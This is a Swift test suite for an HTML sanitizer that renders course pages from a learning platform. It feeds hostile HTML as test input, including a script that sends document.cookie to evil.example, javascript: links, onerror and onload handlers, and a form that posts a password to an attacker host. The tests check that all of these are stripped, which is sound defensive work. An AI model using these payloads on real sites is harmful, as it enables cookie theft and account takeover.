import Foundation
import Testing
@testable import CanvasKit

private let canvas = URL(string: "https://school.example.edu")!

private func read(_ html: String) -> RichText {
    RichText(html: html, baseURL: canvas)
}

@Suite("Canvas HTML, shown safely")
struct RichTextTests {
    @Test("A page with a script, a tracking image and an off-site link shows safely")
    func unsafePage() {
        let text = read("""
            <p onclick="steal()">Welcome to <strong>week 3</strong>.</p>
            <script>document.location = 'https://evil.example/?c=' + document.cookie</script>
            <style>p { display: none }</style>
            <img src="https://tracker.example/pixel.gif?u=42" width="1" height="1" alt="">
            <p>Read <a href="https://elsewhere.example/article" target="_blank">this article<span class="screenreader-only">Links to an external site.</span></a>
               and <a href="javascript:alert(document.cookie)">click here</a>.</p>
            <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onerror="alert(1)" alt="Chart">
            <iframe src="https://video.example/embed/9" title="Lecture recording" onload="steal()"></iframe>
            <form action="https://evil.example/steal"><input name="password" value="hunter2"><button>Send</button></form>
            <link rel="stylesheet" href="https://school.example.edu/mobile.css"><script src="https://school.example.edu/mobile.js"></script>
            """)

        #expect(outline(text) == [
            "Welcome to **week 3**.",
            "Read [this article](https://elsewhere.example/article) and click here.",
            "_Chart_",
            "embed: Lecture recording <https://video.example/embed/9>"
        ])
        // Nothing from the script, style, form or tracker, and nothing that runs code.
        for word in ["evil", "cookie", "alert", "steal", "hunter2", "Send", "display", "mobile", "tracker", "Links to an external"] {
            #expect(!text.plainText.contains(word), "\(word)")
        }
        #expect(links(text.blocks).allSatisfy { ["http", "https", "mailto"].contains($0.scheme) })
        #expect(!links(text.blocks).contains { $0.host() == "tracker.example" })
    }

    @Test("Only web and email links open: files on the device, data, other apps and page anchors don't")
    func linkSchemes() {
        let text = read("""
            <p><a href="file:///etc/hosts">a file</a> <a href="data:text/html,hi">data</a> <a href="ftp://files.example/a">ftp</a>
               <a href="vbscript:run">vb</a> <a href="facetime:someone@example.com">call</a> <a href="#notes">anchor</a>
               <a href="https://school.example.edu/courses/1">web</a> <a href="mailto:prof@school.example.edu">email</a>
               <a href="/courses/1/pages/intro">relative</a></p>
            """)
        #expect(links(text.blocks).map(\.absoluteString) == [
            "https://school.example.edu/courses/1",
            "mailto:prof@school.example.edu",
            "https://school.example.edu/courses/1/pages/intro"
        ])
        // The words stay, without the links.
        #expect(text.plainText.contains("a file data ftp vb call anchor web email relative"))
    }

    @Test("Headings, paragraphs, lists, quotes and code keep their structure")
    func structure() {
        let text = read("""
            <h2>Week 3</h2>
            <p>Read <em>chapter 4</em>, then <b>bold</b>, <code>x = 1</code> and <del>old</del>.<br>New line</p>
            <ol start="3"><li>Third<ul><li>Nested</li></ul></li><li>Fourth</li></ol>
            <ul><li><p>Item with a paragraph</p></li><li></li></ul>
            <blockquote><p>Quoted</p></blockquote><hr>
            <pre>
              let x = 1
                indented
            </pre>
            <dl><dt>Term</dt><dd>Meaning</dd></dl>
            <h3>  </h3>
            """)
        #expect(outline(text) == [
            "## Week 3",
            "Read _chapter 4_, then **bold**, `x = 1` and ~~old~~.\nNew line",
            "3. Third",
            "  - Nested",
            "4. Fourth",
            "- Item with a paragraph",
            "> Quoted",
            "---",
            "```  let x = 1\n    indented```",
            "**Term**",
            "Meaning"
        ])
    }

    @Test("Tables keep rows, headers and spans, and one-column tables are just content")
    func tables() {
        let text = read("""
            <table><caption>Schedule</caption>
              <thead><tr><th>Week</th><th>Topic</th></tr></thead>
              <tbody><tr><td rowspan="2">1</td><td>Cells</td></tr><tr><td>DNA <ul><li>Reading</li></ul></td></tr>
              <tr><td colspan="2">Exam</td></tr><tr><td></td><td> </td></tr></tbody>
            </table>
            <table><tr><td><p>Boxed note</p></td></tr></table>
            """)
        #expect(outline(text) == [
            "**Schedule**",
            "| *Week | *Topic |",
            "| 1 | Cells |",
            "|  | DNA / - Reading |",
            "| Exam (2) |",
            "Boxed note"
        ])
    }

    @Test("Links go to Canvas or the web, pictures and videos stand on their own, and equations show their LaTeX")
    func linksAndImages() {
        let text = read("""
            <p><a href="/courses/1/pages/intro">Intro</a>, <a href="#top">top</a>, <a href="mailto:prof@school.example.edu">email</a>,
               <a href=" JavaScript:alert(1)">x</a>, <a href="vbscript:run">y</a></p>
            <p><img src="/courses/1/files/5/preview?verifier=abc" alt="Cell diagram">
               <img src="https://cdn.example/photos/lab%20bench.jpg"> <img role="presentation" src="/border.png">
               <img src="/courses/1/files/6/preview" alt=""></p>
            <p>Solve <img class="equation_image" src="/equation_images/x%255E2" alt="LaTeX: x^2" data-equation-content="x^2"> today, and <img class="equation_image" alt="LaTeX: y">.</p>
            <video src="https://media.example/clip.mp4"></video><audio><source src="/files/9/download"></audio>
            """)
        #expect(outline(text) == [
            "[Intro](https://school.example.edu/courses/1/pages/intro), top, [email](mailto:prof@school.example.edu), x, y",
            "image: Cell diagram <https://school.example.edu/courses/1/files/5/preview?verifier=abc>",
            "image: lab bench.jpg <https://cdn.example/photos/lab%20bench.jpg> elsewhere",
            "image: border.png <https://school.example.edu/border.png>",
            "image: no name <https://school.example.edu/courses/1/files/6/preview>",
            "Solve `x^2` today, and `y`.",
            "video: clip.mp4 <https://media.example/clip.mp4> elsewhere",
            "audio: no name <https://school.example.edu/files/9/download>"
        ])
    }

    @Test("Lists every link once, keeping a link's words together when its formatting changes")
    func linkList() {
        let text = read("""
            <p><a href="/files/1/download">Syllabus <b>PDF</b></a> and <a href="https://x.example/a">A</a>.</p>
            <ul><li><a href="https://x.example/a">A again</a></li><li><a href="https://x.example/b"></a></li></ul>
            <table><tr><td><a href="mailto:ta@school.example.edu">TA</a></td><td>Office</td></tr></table>
            """)
        #expect(text.links.map(\.text) == ["Syllabus PDF", "A", "TA"])
        #expect(text.links.map(\.isFile) == [true, false, false])
    }

    @Test("Messy HTML still reads: unclosed tags, entities, comments and stray brackets")
    func messy() {
        let text = read("""
            <P>One<p>Two &amp; three&nbsp;&#x2019;s &eacute; &unknown; 5 < 6<!-- <script>hidden</script> --><LI>Loose item<div>Block</b> text</div>
            <![CDATA[raw]]><ul><li>A<li>B</ul><p class=note title='It''s'>Unquoted</p></p></div><?xml nothing?>
            """)
        #expect(outline(text) == [
            "One",
            "Two & three\u{A0}\u{2019}s é &unknown; 5 < 6",
            "Loose item",
            "Block text",
            "raw",
            "- A",
            "- B",
            "Unquoted"
        ])
    }

    @Test("Spaces collapse as in a browser, and empty paragraphs are left out")
    func whitespace() {
        #expect(outline(read("<p>  Lots   of\n\n  space </p><p>&nbsp;</p><p><br></p><div>\n</div><p>a<br> b</p>")) == ["Lots of space", "a\nb"])
        #expect(outline(read("Plain <b>text</b> with no tags around it")) == ["Plain **text** with no tags around it"])
        #expect(read("").isEmpty)
        #expect(RichText(html: nil, baseURL: canvas).isEmpty)
    }

    @Test("Hidden text and text only for screen readers are left out")
    func hidden() {
        let text = read(#"<p>Shown<span style="display: none">secret</span><span hidden>also</span><span class="hidden-readable">math</span></p>"#)
        #expect(outline(text) == ["Shown"])
    }

    @Test("Very deep nesting and unclosed raw text don't break it")
    func extremes() {
        let deep = String(repeating: "<div><b>", count: 5_000) + "Deep" + String(repeating: "</b></div>", count: 5_000)
        #expect(read(deep).plainText == "Deep")
        #expect(outline(read("<p>Before</p><script>never closed <p>After</p>")) == ["Before"])
        #expect(outline(read("<p>Cut off <a href=\"https://x.example")) == ["Cut off"])
    }
}
